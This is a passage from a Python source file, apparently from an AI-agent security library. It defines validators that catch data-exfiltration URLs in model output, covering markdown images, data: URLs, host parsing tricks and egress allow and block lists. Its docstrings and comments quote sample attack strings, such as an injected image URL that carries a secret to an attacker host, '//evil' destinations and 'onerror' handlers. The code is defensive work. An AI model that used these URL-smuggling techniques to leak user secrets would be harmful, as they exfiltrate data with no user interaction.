    uses; all are read, which fails closed); None if ``url`` is not a
    data: URL. Decoded as the WHATWG data: URL processor does: the fragment dropped, the body
    percent-decoded, then forgiving-base64-decoded if the type ends in ";base64". Raises
    ValueError for a base64 body that does not decode."""
    url = re.sub(r"[\t\n\r]", "", url.strip(_URL_TRIM)).partition("#")[0]
    if not (m := _DATA_URL.match(url)):
        return None
    body = unquote_to_bytes(url[m.end() :])
    if _DATA_BASE64.search(m[1].rstrip(_ASCII_WS)):
        body = _BASE64_WS.sub(b"", body)
        if len(body) % 4 == 0:
            body = body.removesuffix(b"=").removesuffix(b"=")
        if len(body) % 4 == 1 or not re.fullmatch(rb"[A-Za-z0-9+/]*", body):
            raise ValueError("invalid base64")
        body = binascii.a2b_base64(body + b"=" * (-len(body) % 4))
    # ASCII in UTF-16 always has a zero byte; ISO-2022-JP needs ESC to leave ASCII.
    encodings = ["utf-8"] + ["utf-16-le", "utf-16-be"] * (b"\0" in body)
    encodings += ["iso2022_jp"] * (b"\x1b" in body)
    # Shift_JIS, GBK/GB18030 and Big5 (as WHATWG decodes them) take "\" as a trail byte, so
    # "\x81\\" swallows it and the next quote ends a CSS string. The URL's charset or an
    # @charset rule can pick one; gb18030 pairs every lead byte 0x81-0xFE, so all fail closed.
    encodings += ["cp932", "gb18030", "big5hkscs"] * bool(re.search(rb"[\x80-\xff]", body))
    return list(dict.fromkeys(body.decode(e, "replace") for e in encodings))


def _css_unescape(text: str) -> str:
    """CSS escapes decoded, except that one which gives a quote, parenthesis, backslash or
    space stays escaped: in CSS it is a plain character, so it must not end a string or
    url() in the regexes that read this. They decode it with _CSS_KEPT."""

    def char(m: re.Match[str]) -> str:
        if m[1]:
            n = int(m[1], 16)
            c = chr(n) if 0 < n <= 0x10FFFF and not 0xD800 <= n <= 0xDFFF else "\ufffd"
        else:
            c = m[2] or ""  # an escaped newline is a line continuation
        return "\\" + c if c and c in _CSS_SYNTAX else c

    if "\\" not in text:
        return text
    # CSS reads CR, CRLF and form feed as a newline, so "\" + form feed is a continuation too.
    return _CSS_ESCAPE.sub(char, _CSS_NEWLINE.sub("\n", text))


# A line start, inside any block quote or list item, where an HTML block may begin.
# Also a footnote definition ("[^1]: <pre>") and a leading BOM, as _MD_REF_DEF reads them; ">"
# needs no space after it.
_CONTAINER = (
    r"(?m)^\ufeff?(?:[ \t]*(?:>|[-+*](?=[ \t]|$)|\d{1,9}[.)](?=[ \t]|$)"
    r"|\[\^(?:\\[\s\S]|[^\[\]\\]){1,999}\]:))*[ \t]*"
)
_HTML_BLOCK = re.compile(_CONTAINER + "<")
_HTML_BLOCK_LONG = re.compile(_CONTAINER + r"<(?:(?:pre|script|style|textarea)\b|[!?])", re.I)


def _code_spans(text: str) -> list[tuple[int, int]]:
    """CommonMark code spans: a backtick run closes at the next run of the same length in the
    same paragraph. A span never crosses a blank line: a stray backtick two paragraphs apart
    must not hide the image between them. A paragraph where a pair crosses a line or "|" that
    may end a block or table cell (_SPAN_BREAK) gets no code spans: it fails closed.

    Other syntax can take a backtick before a span does: autolinks and raw HTML
    (``<https://ok/`>``), a backslash escape (``\\` ``), and a link destination, title or
    reference label after "]", or a definition after "]:" (``[x](https://ok/`)``). Rather than
    mirror each renderer, a paragraph where a backtick run is escaped or sits between a "<" and
    a ">", or where a span opens after a line starting "<" (also in a quote or list item) or
    after a "](", "][" or "]:", gets no code spans: it fails closed. After a line starting
    "<pre", "<script", "<style", "<textarea", "<!" or "<?" (an HTML block that may run past a
    blank line) no span counts. An HTML block (a line starting "<div" or "<x-y>") keeps backticks literal
    and runs to the blank line, so an unclosed tag after it ("<div>\n`<form a=b `") is live."""
    found = list(re.finditer(r"(?<!\\)(\\*)(`+)", text))  # linear: starts a backslash run
    runs = [m.span(2) for m in found]
    escaped = [len(m[1]) % 2 == 1 for m in found]
    breaks = [m.start() for m in _BLANK_LINE.finditer(text)]
    maybe = [m.start() for m in _SPAN_BREAK.finditer(text)]
    opens = [m.start() for m in re.finditer("<", text)]
    closes = [m.start() for m in re.finditer(">", text)]
    # A lone CR ends a line too ("Hi\r<pre>"), which "^" does not see; same length, same offsets.
    lines = re.sub(r"\r(?!\n)", "\n", text)
    blocks = [m.end() for m in _HTML_BLOCK.finditer(lines)]  # may start an HTML block
    # One that may run past a blank line (types 1-5: <pre>, <!--, <?...): none after it.
    if raw := _HTML_BLOCK_LONG.search(lines):
        text_end = raw.end()
    else:
        text_end = len(text) + 1
    links = [m.start() for m in re.finditer(r"\][(\[:]", text)]

    def between(positions: list[int], lo: int, hi: int) -> bool:
        i = bisect.bisect_left(positions, lo)
        return i < len(positions) and positions[i] < hi

    following: list[int | None] = [None] * len(runs)
    paragraphs = [bisect.bisect_left(breaks, start) for start, _ in runs]
    unsure: set[int] = set()  # paragraphs where other syntax may take a backtick
    last: dict[int, int] = {}
    paragraph = None
    for k in range(len(runs) - 1, -1, -1):  # next run of each length, linear
        here = paragraphs[k]
        if here != paragraph:
            last, paragraph = {}, here
        n = runs[k][1] - runs[k][0]
        following[k] = last.get(n)
        last[n] = k
        first = breaks[here - 1] if here else 0
        end = breaks[here] if here < len(breaks) else len(text)
        start, stop = runs[k]
        if escaped[k] or (between(opens, first, start) and between(closes, stop, end)):
            unsure.add(here)
    found_spans, k = [], 0
    while k < len(runs):
        j = following[k]
        if j is None:
            k += 1  # an unmatched run is literal backticks
        else:
            here = paragraphs[k]
            # Only an opener is checked here: "`![a](//x)`" closes after a "](" of its own.
            first = breaks[here - 1] if here else 0
            if (
                between(links, first, runs[k][0])
                or between(blocks, first, runs[k][0] + 1)
                or between(maybe, runs[k][1], runs[j][0])
            ):
                unsure.add(here)
            found_spans.append((here, runs[k][0], runs[j][1]))
            k = j + 1
    return [
        (start, stop)
        for here, start, stop in found_spans
        if here not in unsure and start < text_end
    ]


code_spans = _code_spans


def _md_target(text: str, pos: int, dests: list[str], refs: list[str]) -> bool:
    """Record the inline destination or reference label that starts at ``pos``, if any."""
    if (m := _MD_DEST.match(text, pos)) and (found := _md_urls(_md_dest(m))):
        dests += found
    elif (m := _MD_LABEL.match(text, pos)) and m[1]:
        refs.append(m[1])
    else:
        return False
    return True


def _md_images(text: str) -> tuple[list[str], list[str]]:
    """Inline image destinations and reference labels, with alt text nested to any depth.

    One pass with a bracket stack, as CommonMark matches brackets: a regex for balanced
    brackets stops at a fixed depth, and "![a[b[c]]](//evil/x)" is still an image.

    Fails closed where this scan and a renderer can disagree. Raw HTML, autolinks and code
    spans bind tighter than brackets, so a "[" or "]" inside one (``![<b title="]">](//x)``)
    is text to a renderer but a bracket here. So once an image has opened, a destination
    after a "]" with no "[" to match, or after a "]" while an image is still open below it,
    counts as an image too. So does one after any later "]" in the paragraph once an image
    closed with no target or with a "<" or "`" in its alt: its "]" may be hidden in one of
    those, and the real one closes an enclosing link (``[![<https://a/]>x](//evil)](//ok)``).
    Likewise once a link or label closes inside an open alt: its target can hide the "]".
    """
    dests: list[str] = []
    refs: list[str] = []
    stack: list[tuple[int, bool]] = []  # (index after "[", opened by "![")
    images_open = 0  # image openers on the stack
    seen_image = suspect = False  # suspect: an image closed early, see the docstring
    spans = _code_spans(text)
    breaks = [m.start() for m in _BLANK_LINE.finditer(text)]
    s = paragraph = 0
    for t in _MD_BRACKET.finditer(text):
        while paragraph < len(breaks) and breaks[paragraph] < t.start():
            # Brackets never pair across a blank line: an unfinished "![" in one paragraph
            # must not turn a link in the next one into an image.
            paragraph += 1
            stack.clear()
            images_open, seen_image, suspect = 0, False, False
        while s < len(spans) and spans[s][1] <= t.start():
            s += 1
        if s < len(spans) and spans[s][0] <= t.start():
            continue  # a code span binds tighter than brackets: "![a`]`](//x)" is one image
        if t[0][0] == "\\":
            continue  # an escaped character is not a bracket
        if t[0] != "]":
            image = t[0] == "!["
            stack.append((t.end(), image))
            images_open += image
            seen_image |= image
        elif not stack:
            if seen_image:  # an unmatched "]" after an image: alt with hidden brackets
                _md_target(text, t.end(), dests, refs)
        else:
            start, image = stack.pop()
            images_open -= image
            if not image and (images_open or suspect):  # a "[...](" inside an open alt
                _md_target(text, t.end(), dests, refs)
                # Its title or destination can hide the alt's "]": ``![[a](x "](//ok)")y](//evil)``.
                suspect |= images_open > 0
            if image:
                end = t.end()
                alt = text[start : t.start()]
                suspect |= "<" in alt or "`" in alt
                # ![alt] and ![alt][] use the alt text as the label. A label has no brackets
                # and at most 999 characters, which also keeps nested alts from costing N^2.
                # So does ![alt](...) when cmark finds no valid destination in the "(...)"
                # ("![r](not a link)"): the label is added after any "(", which fails closed.
                if not (target := _md_target(text, end, dests, refs)):
                    suspect = True
                    # Python-Markdown takes the label after one space or line end: "![a] [r]".
                    gap = 2 if text.startswith("\r\n", end) else 1  # read as one "\n"
                    if text[end : end + 1].isspace() and (m := _MD_LABEL.match(text, end + gap)):
                        refs.append(m[1])
                if (
                    (not target or text.startswith("(", end))
                    and t.start() - start <= 999
                    and _MD_LABEL.fullmatch(text, start - 1, end)
                ):
                    refs.append(alt)
    return dests, refs


_LINE = re.compile(r"([^\r\n]*)(\r\n|\r|\n|$)")
# Up to 3 spaces, or more after a blank line (a fence in a list item, or indented code).
_FENCE_OPEN = re.compile(r"( *)(`{3,}(?=[^`]*\Z)|~{3,})")
_FENCE_LIKE = re.compile(r"```|~~~")
# A line that may start an HTML block, also inside a list item or block quote ("- <div>"),
# or open a <style> whose CSS runs on through the code a renderer writes after it (code is
# HTML-escaped, but CSS needs no "<").
_FENCE_STOP = re.compile(_CONTAINER.removeprefix("(?m)^") + "<|.*<style", re.IGNORECASE)
# A table's delimiter row (|---|:--:|): the rows after it, up to a blank line, are the table's.
_TABLE_RULE = re.compile(r" {0,3}\|?(?:[ \t]*:?-+:?[ \t]*\|)+(?:[ \t]*:?-+:?[ \t]*)?")


def _outside_fences(text: str) -> str:
    """``text`` with the bodies of fenced code blocks blanked: a renderer shows them as code,
    so markup there fetches and runs nothing.

    Only a block every CommonMark renderer reads as code is blanked, which fails closed. Its
    opener has up to 3 spaces before it, or more after a blank line, where it is in a list
    item or indented code: code either way. Every body line is blank or indented as far as
    the opener (a line indented less ends the list item the block may be in). The closer is
    the opener's run, alone, indented as far (an unclosed fence is text to some renderers).
    Body lines with a shorter run of the opener's character, or the other character's, are
    code to all of them (nested examples). Any other line with a fence run, outside or inside
    a block, may open or close a fence where this scan does not and shift every block after
    it, so nothing from there on is blanked. Nor is anything after a _FENCE_STOP line (in an
    HTML block a fence line is raw HTML) or a fence right after a table's row, which a renderer
    may read as one more row."""
    out: list[str] = []
    pos, opener, indent, start, prev = 0, "", 0, -1, ""
    table = False
    for m in _LINE.finditer(text):
        line = m[1]
        table = bool(line.strip(" \t")) and (table or bool(_TABLE_RULE.fullmatch(line)))
        if opener:
            if line.strip(" \t"):
                lead = len(line) - len(line.lstrip(" "))
                run = line.strip(" \t")
                tab = "\t" in line[: len(line) - len(line.lstrip(" \t"))]
                if lead < indent:
                    break
                if run == opener and lead <= max(indent, 3) and not tab:
                    out += (text[pos:start], re.sub(r"[^\r\n]", " ", text[start : m.start()]))
                    pos, opener = m.start(), ""
                elif run.startswith(opener) and (tab or lead <= indent + 3):
                    # A longer run closes it in CommonMark, not in every renderer. So may one
                    # indented up to 3 past the list item the block may be in (its content
                    # starts at or before the opener's indent), or one after a tab.
                    break
        elif (
            (f := _FENCE_OPEN.match(line))
            and (len(f[1]) <= 3 or not prev.strip(" \t"))
            and not (table and "|" in prev)
        ):
            opener, indent, start = f[2], len(f[1]), m.end()
        elif _FENCE_LIKE.search(line) or _FENCE_STOP.match(line):
            break
        prev = line
        if not m[2]:
            break
    return "".join(out) + text[pos:]


outside_fences = _outside_fences


# A query or fragment value that is encoded data: base64 (upper, lower and digits) or hex.
# One click sends it, like a credential: ?d=c2VjcmV0LWNvZGU. Ids in links are short
# (?v=dQw4w9WgXcQ) or in the path; so is a single-page app's route in the fragment (#/Users/x,
# #!/x), whose segments are checked no more than a path's.
_LINK_DATA = re.compile(
    r"(?:[?&;=]|#(?!!?/))(?:(?=[\w+/-]*\d)(?=[\w+/-]*[A-Z])(?=[\w+/-]*[a-z])[\w+/-]{12,}"
    r"|(?=[0-9a-fA-F]*\d)(?=[0-9a-fA-F]*[a-fA-F])[0-9a-fA-F]{16,})(?![\w+/-])"
)


def _host_allowed(host: str, allowed: Sequence[str]) -> bool:
    from agentsec.sandbox.validators import host_matches as _host_matches

    # An IPv6 zone ID ("[::1%25.good.com]") is free text that curl drops before connecting to
    # the bare address; _host_matches never matches an IP literal against "*.". Only an IPv6
    # host has ":", so a percent-encoded DNS name under an allowed suffix still matches.
    return not (":" in host and "%" in host) and _host_matches(host, allowed)


class ExfilLinkValidator:
    """Flags URLs that could smuggle data out when a client renders or fetches them.

    Markdown/HTML images are auto-fetched by many chat UIs, so an injected
    ``![x](https://attacker/?d=<secret>)`` leaks with zero user interaction.
    Any URL to a host outside ``allowed_hosts`` is reported. Images are always
    treated as violations; plain links honour ``links_action``, except that a link carrying
    a credential gets ``action``: one click sends it. Markup in a fenced code block is shown
    as code, so its URLs are links, not images.
    """

    name = "exfil_link"

    def __init__(
        self,
        allowed_hosts: Sequence[str] = (),
        *,
        action: Action = Action.REDACT,
        links_action: Action | None = None,
    ) -> None:
        self.allowed_hosts = tuple(allowed_hosts)
        self.action = action
        self.links_action = links_action or action

    def _external_urls(self, text: str) -> tuple[list[str], list[str]]:
        images = _fetched_urls(_outside_fences(text))
        image_set = set(images)
        bad_images = [u for u in images if self._bad_hosts(u)]
        # A link with no host ("//", "https:") cannot reach another host, and sanitize cannot
        # remove it, so counting it would withhold answers such as code with "fn[x](// ...".
        bad_links = [
            u
            for u in _linked_urls(text)
            if u not in image_set and not self._host_less(u) and self._bad_hosts(u)
        ]
        return bad_images, bad_links

    @classmethod
    def _host_less(cls, url: str) -> bool:
        """True for a scheme or slashes with no host ("https:", "//"). Host characters are legal
        scheme characters, so "www.evil.example:" also looks like a bare scheme, but GFM drops
        the trailing ":" and links to http://www.evil.example: only skip what has no host."""
        return bool(_NO_HOST.fullmatch(url)) and cls._fetch_host(url)[1] is None

    @staticmethod
    def _fetch_hosts(url: str, depth: int = 0) -> list[tuple[bool, str | None]]:
        """_fetch_host of ``url`` as written and with character references decoded.

        Attribute values and markdown destinations are decoded once; a <style> element's
        text, autolinks and bare URLs are not, so "https://ok.com&num;@evil" goes to evil
        there. Both readings are checked, which fails closed.

        A data: URL is decoded and the URLs it fetches are read instead: as a stylesheet
        ("data:text/css,@import url(https%3A//evil)") it imports them with no click. One that
        cannot be decoded, or nested past _DATA_URL_DEPTH, reads as an unreadable host.

        A host ending in "&" is dropped: it is what the raw reading of "https://ok.com&#47;x"
        gives when "#" cuts it. No public TLD and no IP literal ends in "&", so it reaches no
        server, and the decoded reading of the same URL is still checked. A host with "&"
        anywhere else ("ok.com&sol;.evil.example") can be a subdomain and is kept."""
        readings: dict[tuple[bool, str | None], None] = {}
        for u in dict.fromkeys((url, _unescape(url))):
            try:
                texts = _data_url_texts(u)
            except ValueError:  # base64 a browser cannot decode: fail closed
                texts = []
            if texts is None:
                readings[ExfilLinkValidator._fetch_host(u)] = None
                # A markdown renderer percent-encodes a "\" it keeps ("ok.com\a@evil" is
                # "ok.com%5Ca@evil", host evil). A host still holding "%5C" fails to parse in
                # a browser and reaches no server, so only a reading past it counts.
                if "\\" in u:
                    pct = ExfilLinkValidator._fetch_host(u.replace("\\", "%5C"))
                    if "%5c" not in (pct[1] or "").lower():
                        readings[pct] = None
            elif not texts or depth >= _DATA_URL_DEPTH:
                readings[(True, None)] = None  # unreadable: an http(s) URL with no host
            else:
                # A data: stylesheet's @import and url() are fetched with no click.
                for inner in dict.fromkeys(i for t in texts for i in _fetched_urls(t)):
                    readings.update(
                        dict.fromkeys(ExfilLinkValidator._fetch_hosts(inner, depth + 1))
                    )
        return [r for r in readings if not (r[1] or "").endswith("&")]

    def _bad_hosts(self, url: str) -> list[str | None]:
        """Hosts of the readings of ``url`` that fail the check; None is an unreadable host."""
        return [
            host
            for is_http, host in self._fetch_hosts(url)
            # An http(s) URL whose host we cannot read is treated as external (fail closed).
            if is_http and (host is None or not _host_allowed(host, self.allowed_hosts))
        ]

    @staticmethod
    def _fetch_host(url: str) -> tuple[bool, str | None]:
        """``(is_http, host)`` as a browser would fetch ``url``; host None if unreadable.

        urlsplit disagrees with browsers (the WHATWG URL parser) in ways that hide the
        real host, so normalise first:
        - tabs/newlines are dropped and "\\" is read as "/", so "https://evil\\@ok/"
          goes to evil, not ok (_fetch_hosts also reads "\\" as a markdown renderer
          writes it, "%5C");
        - "//host/x" is a network-path reference fetched from ``host`` with the page's
          scheme;
        - for http(s), any number of slashes after the scheme is accepted, so
          "https:/evil/" and "https:///evil/" both go to evil;
        - leading/trailing spaces (Unicode ones too) and controls are stripped, so
          " https://evil" goes to evil (_fetch_hosts also reads it with character
          references decoded, so "https&#58;//evil" goes to evil);
        - "www.host/x" is read as "http://www.host/x", as GFM autolinks it.
        """
        url = url.strip(_URL_TRIM)
        url = re.sub(r"[\t\n\r]", "", url).replace("\\", "/")
        if url.startswith("//"):
            url = "https:" + url
        elif url[:4].lower() == "www.":
            url = "http://" + url
        m = re.match(r"(?i)(https?):/*", url)
        if not m:
            # relative URLs fetch nothing new; _fetch_hosts reads data: URLs, and
            # DangerousContentValidator javascript: ones
            return False, None
        try:
            return True, urlsplit(f"{m.group(1)}://{url[m.end() :]}").hostname
        except ValueError:  # e.g. a malformed "[...]" host
            return True, None

    def _link_action(self, url: str) -> Action:
        # The decoded reading too: pa%73sword=hunter2 is password=hunter2 to the server.
        if self.links_action == Action.WARN and (
            SecretLeakValidator().check(url)
            or SecretLeakValidator().check(unquote(url))
            or _LINK_DATA.search(unquote(url))
        ):
            return self.action
        return self.links_action

    def check(self, text: str) -> list[Violation]:
        images, links = self._external_urls(text)

        def host(u: str) -> str:
            return self._bad_hosts(u)[0] or "unparseable host"

        out = [Violation(self.name, f"external image URL ({host(u)})", self.action) for u in images]
        out += [
            Violation(self.name, f"external URL ({host(u)})", self._link_action(u)) for u in links
        ]
        return out

    def sanitize(self, text: str) -> str:
        images, links = self._external_urls(text)
        for u in sorted(set(images), key=len, reverse=True):
            # A scheme or "//" with no host ("https:", "//") has nothing to remove, and
            # replacing it would rewrite every link in the answer. Left alone it is still a
            # violation: OutputGuard's re-check then blocks the answer.
            if not self._host_less(u):
                text = text.replace(u, "[removed-external-url]")
        for u in sorted(set(links), key=len, reverse=True):
            if self._link_action(u) == Action.REDACT:
                text = text.replace(u, "[removed-external-url]")
        return text


# Any http(s) URL or "www." name anywhere in the text, markup or not ("https:evil" and
# "https:/evil" are fetched from evil too). Ends only at an ASCII space, a control or a quote.
_ANY_URL = re.compile(
    r"(?<![a-z0-9+.-])https?:[^\x00-\x20<>\"'`]+|(?<![\w.@/-])www\.[^\x00-\x20<>\"'`]+",
    re.IGNORECASE,
)
# What GFM drops from the end of an autolink: never part of the URL a click follows.
_PROSE_TAIL = ".,;:!?)"
_EMPHASIS_TAIL = "*_~"
# A URL whose authority ends before its end ("https://h/", "www.h?x"): trimming its tail
# cannot touch the host.
_SCHEME_SLASHES = re.compile(r"(?:https?:)?[/\\]*", re.IGNORECASE)


def _has_path(url: str) -> bool:
    rest = url[_SCHEME_SLASHES.match(url).end() :]  # type: ignore[union-attr]  # always matches
    return any(c in rest for c in "/\\?#")


class _FromProfile:
    """Default marker: take the setting from the profile."""


FROM_PROFILE = _FromProfile()


class EgressAllowlistValidator(ExfilLinkValidator):
    """Every URL in the output must point at an allowed domain: images, links and bare text.

    :class:`ExfilLinkValidator` decides by markup what a client fetches (an image, a srcset,
    a stylesheet) and what needs a click, and lets plain links through with ``links_action``.
    That takes a parser for every way markdown and HTML can hide a fetch. With an allowlist
    of the domains answers may point at, none of that matters: any http(s) or "www." URL to
    another host, in any markup, in a code block, or only after decoding (entities, escapes,
    percent-encoding), is removed; if it cannot be removed the answer is withheld. ``allowed``
    takes exact hosts and ``*.example.com`` for subdomains. An empty list allows no URL.

    Costs utility where answers cite the web: list the domains they may cite.
    """

    name = "egress_allowlist"

    def __init__(self, allowed: Sequence[str], *, action: Action = Action.REDACT) -> None:
        # WARN reports every URL off the list and changes nothing: profile monitor.
        super().__init__(allowed, action=action, links_action=action)

    def _bad_hosts(self, url: str) -> list[str | None]:
        bad = super()._bad_hosts(url)
        # "(see https://ok.com/docs)." in prose: the ")." is not part of the link. Trimmed
        # only after a path, where it cannot reach the host: "https://ok.com)" in an href goes
        # to the host "ok.com)", so a host-final tail is never trimmed (fails closed: a bare
        # "(https://ok.com)" in prose is removed too).
        trimmed = url.rstrip(_PROSE_TAIL + _EMPHASIS_TAIL)
        if bad and trimmed != url and _has_path(trimmed) and not super()._bad_hosts(trimmed):
            return []
        return bad

    def _external_urls(self, text: str) -> tuple[list[str], list[str]]:
        images, links = super()._external_urls(text)
        seen = set(images) | set(links)
        for reading in (text, *_variants(text)):
            if "http" in reading.lower() or "www." in reading.lower():
                links += [
                    u
                    for u in dict.fromkeys(_ANY_URL.findall(reading))
                    if u not in seen and self._bad_hosts(u)
                ]
                seen.update(links)
        return images, links

    def check(self, text: str) -> list[Violation]:
        detail = {"reason_code": "egress.not_allowlisted"}
        return [dataclasses.replace(v, detail=detail) for v in super().check(text)]


# Code points UTS-46 maps to nothing: soft hyphen, zero-width space, word joiner, BOM, the
# combining grapheme joiner and variation selectors. "a\u00adb.example" is a.b... to a browser.
_UTS46_IGNORED = frozenset(
    [0xAD, 0x34F, *range(0x180B, 0x180E), 0x180F, 0x200B, 0x2060, 0x2064, *range(0xFE00, 0xFE10)]
    + [0xFEFF, *range(0x1BCA0, 0x1BCA4), *range(0xE0100, 0xE01F0)]
)  # code point sets, not a regex class: CodeQL misreads non-BMP ranges in a class
# Every Default_Ignorable_Code_Point. Those not dropped above (the Hangul fillers, U+17B4/5) are
# ignored only by newer UTS-46 tables, so such a host is refused rather than guessed at.
_DEFAULT_IGNORABLE = frozenset(
    [0xAD, 0x34F, 0x61C, 0x115F, 0x1160, 0x17B4, 0x17B5, *range(0x180B, 0x1810)]
    + [*range(0x200B, 0x2010), *range(0x202A, 0x202F), *range(0x2060, 0x2070), 0x3164]
    + [*range(0xFE00, 0xFE10), 0xFEFF, 0xFFA0, *range(0xFFF0, 0xFFF9), *range(0x1BCA0, 0x1BCA4)]
    + [*range(0x1D173, 0x1D17B), *range(0xE0000, 0xE1000)]
)

_UTS46_DEVIATIONS = {"\u00df": "\u00df", "\u03c2": "\u03c2", "\u1e9e": "\u00df"}


def _browser_host(raw: str) -> str | None:
    """A urlsplit hostname as a WHATWG browser connects to it, or None if it cannot be read.

    Browsers percent-decode the host and apply UTS-46 (non-transitional) mapping, so
    "a%2Db.example", "\uff41-b.example" and "a-b\u3002example" all reach a-b.example. The
    mapping here is NFKC plus case folding with ignored code points dropped, keeping "\u00df"
    and "\u03c2" as browsers do. Other format characters (joiners, bidi controls), other
    default-ignorable code points and code points Python's Unicode tables do not know are
    refused: a newer browser may map them to ASCII ("\U0001ccd6" is "a" in Unicode 16).
    """
    from agentsec.sandbox.validators import ascii_host as _ascii_host

    try:
        host = "".join(c for c in unquote(raw, errors="strict") if ord(c) not in _UTS46_IGNORED)
    except UnicodeDecodeError:
        return None
    if not host.isascii():
        if any(ord(c) in _DEFAULT_IGNORABLE for c in host) or any(
            ch.isspace() or unicodedata.category(ch) in {"Cc", "Cf", "Cn", "Co", "Cs"}
            for ch in host
        ):
            return None
        # UTS-46 case-folds (Cherokee, sigma) but keeps the deviations sharp s and final sigma when
        # typed as such; capital sharp s maps to sharp s. Per-character NFKC, then the whole host.
        host = "".join(
            _UTS46_DEVIATIONS.get(ch) or unicodedata.normalize("NFKC", ch).casefold() for ch in host
        )
        host = unicodedata.normalize("NFKC", host).replace("\u3002", ".")
        # Punycode is quadratic in a label's distinct code points, and its output is never shorter
        # than its input, so a host past the 253-character DNS limit is refused before encoding.
        if len(host) > 254:
            return None
        try:
            host = ".".join(
                label if label.isascii() else "xn--" + label.encode("punycode").decode()
                for label in host.split(".")
            )
        except UnicodeError:
            return None
    return _ascii_host(host)


browser_host = _browser_host


class BlocklistLinkValidator(ExfilLinkValidator):
    """Redacts links and images whose host is on an egress blocklist (docs/design/EGRESS_BLOCKLIST.md).

    Reuses ExfilLinkValidator's browser-accurate host parsing, so both agree on the host. Hosts
    are matched against domain lists and IP literals only, never resolved: resolving every link
    in an answer would let a model make the gateway send DNS queries to a domain it chose.
    ``on_hit`` gets audit fields once per host.
    """

    name = "egress_blocklist"

    def __init__(
        self, blocklist: Any, on_hit: Callable[[dict[str, Any]], object] | None = None
    ) -> None:
        super().__init__(action=Action.REDACT)
        self.blocklist = blocklist
        self._on_hit = on_hit
        self._reported: set[str] = set()  # holdback rescans the same text; audit each host once

    def _bad_hosts(self, url: str) -> list[str | None]:
        # An unreadable host is None, so check() reports it as such, not as blocklisted.
        return [
            raw if hits else None
            for is_http, raw in self._fetch_hosts(url)
            if is_http and (hits := self._hits(url, raw)) != []
        ]

    def _hits(self, url: str, raw: str | None) -> list[Any] | None:
        """Blocklist hits for a host of the URL, or None for a host that is unreadable."""
        from agentsec.sandbox.validators import parse_ip_literal as _parse_ip_literal

        # Fail closed: ExfilLinkValidator passes such a host under a wildcard or links_action=warn.
        host = _browser_host(raw) if raw else None
        if host is None:
            return None
        if self.blocklist.excepted(host):
            return []
        hits = self.blocklist.match_domain(host)
        literal = _parse_ip_literal(host)
        if not hits and literal is not None:
            hits = self.blocklist.match_ip(literal)
        for hit in hits:
            if host not in self._reported and self._on_hit is not None:
                self._reported.add(host)
                digest = hashlib.sha256(url.encode("utf-8", "surrogatepass")).hexdigest()
                self._on_hit(
                    {"source": "model_text", "tool": None, "argument": None,
                     "url_sha256": digest, **self.blocklist.record(hit, host, None)}
                )  # fmt: skip
        return hits

    def check(self, text: str) -> list[Violation]:
        images, links = self._external_urls(text)

        def reason(host: str | None) -> str:
            return f"blocklisted URL ({host})" if host else "URL with unreadable host"

        return [
            Violation(self.name, reason(self._bad_hosts(u)[0]), self.action) for u in images + links
        ]


def _scheme(word: str) -> re.Pattern[str]:
    # Browsers drop tabs, newlines and other control characters inside a URL scheme, so
    # "java<TAB>script:" executes even though it does not contain the word "javascript".
    # A markdown destination drops a backslash escape, so "javascript\:" is the scheme too.
    gap = r"[\s\x00-\x1f]*"
    return re.compile(gap.join(word) + gap + r"\\?:", re.IGNORECASE)


class _InTagEventHandler:
    """Any on* attribute inside a tag, with the ``search``/``sub`` shape of a pattern.

    A deny-list of handler names always misses some (onbegin, onpageshow, ...), and
    requiring a tag keeps prose and code like "one = 1" from matching. Tags are tokenised
    as the HTML tokenizer does: a quote opens a value only right after "=", so
    ``<img title=">" onerror=...>`` is one tag and ``title="online=true"`` is not a handler,
    while the stray quote in ``src=x' onerror=...`` is part of an unquoted value. One regex
    doing all of it retries from every "<" and is quadratic; finding tags first
    (non-overlapping) and then attributes inside each keeps it linear.
    """

    # An attribute name runs to whitespace, "/", ">" or "="; quotes are ordinary characters.
    # Only HTML whitespace (tab, LF, FF, CR, space) separates: "\xa0" or "\x0b" is part of a
    # name or unquoted value to a browser, so a quote after it does not open a quoted value.
    _ATTR_SRC = r"""([^\t\n\f\r />][^\t\n\f\r />=]*)(?:([\t\n\f\r ]*=)[\t\n\f\r ]*(?:"([^"]*)"|'([^']*)'|([^\t\n\f\r >]*)))?"""
    # Comments and bogus comments ("<!x", "<?", "</ ") are consumed before tags, as the
    # tokenizer does, so a fake tag's quote inside one cannot swallow the real tag after
    # "-->". An unclosed comment runs to the end of the text, as in a browser. "<!--" is not
    # a comment inside title/style/textarea/... or in markdown (unclosed or invalid inline
    # comments render as text), so a second, comment-blind pass runs too: fail closed.
    _COMMENT = r"<!--(?:-?>|[\s\S]*?--!?>|[\s\S]*)|<(?:![^>]*|\?[^>]*|/(?![a-z])[^>]*)>?|"
    _BLIND = re.compile(r"<[a-z][^\t\n\f\r />]*(?:[\t\n\f\r /]+|" + _ATTR_SRC + ")*", re.IGNORECASE)
    _TAG = re.compile(_COMMENT + _BLIND.pattern, re.IGNORECASE)
    # Markdown prints a construct with an invalid tag or attribute name, a code span or a
    # blank line as text, so a tag inside its quoted "value" is live HTML. A third pass reads
    # browser names but no "<" anywhere, so every tag start is read (a"b is a name to a browser,
    # as in an HTML block). A fourth reads a tag at every "<" with quoted values that may hold
    # "<", as markdown does. Like a markdown tag it has no "<" or quote outside a quoted value,
    # so its tags overlap only through quoted values and the reads stay linear ("<a<a<a...").
    _NO_LT = re.compile(_BLIND.pattern.replace("[^", "[^<"), re.IGNORECASE)
    _PASSES = (_TAG, _BLIND, _NO_LT)
    _AT_EVERY_LT = re.compile(
        "(?=(" + _BLIND.pattern.replace("[^\\t", "[^<\"'\\t") + "))", re.IGNORECASE
    )
    _ATTR = re.compile(_ATTR_SRC)
    _HANDLER = re.compile(r"on[a-z]+", re.IGNORECASE)

    @classmethod
    def _spans(cls, tag: str) -> list[tuple[int, int]]:
        if tag[1] in "!?/":
            return []  # a comment: nothing in it is an element
        start = re.match(r"<[^\t\n\f\r />]*", tag).end()  # type: ignore[union-attr]
        return [
            (m.start(1), m.end(2))
            for m in cls._ATTR.finditer(tag, start)
            if m[2] and cls._HANDLER.fullmatch(m[1])
        ]

    @classmethod
    def _tags(cls, text: str) -> Iterator[tuple[int, int]]:
        """(start, end) of each tag every pass reads; the fourth pass's tags overlap."""
        yield from (m.span() for p in cls._PASSES for m in p.finditer(text))
        yield from (m.span(1) for m in cls._AT_EVERY_LT.finditer(text))

    @staticmethod
    def _cut(text: str, spans: Iterable[tuple[int, int]], repl: str) -> str:
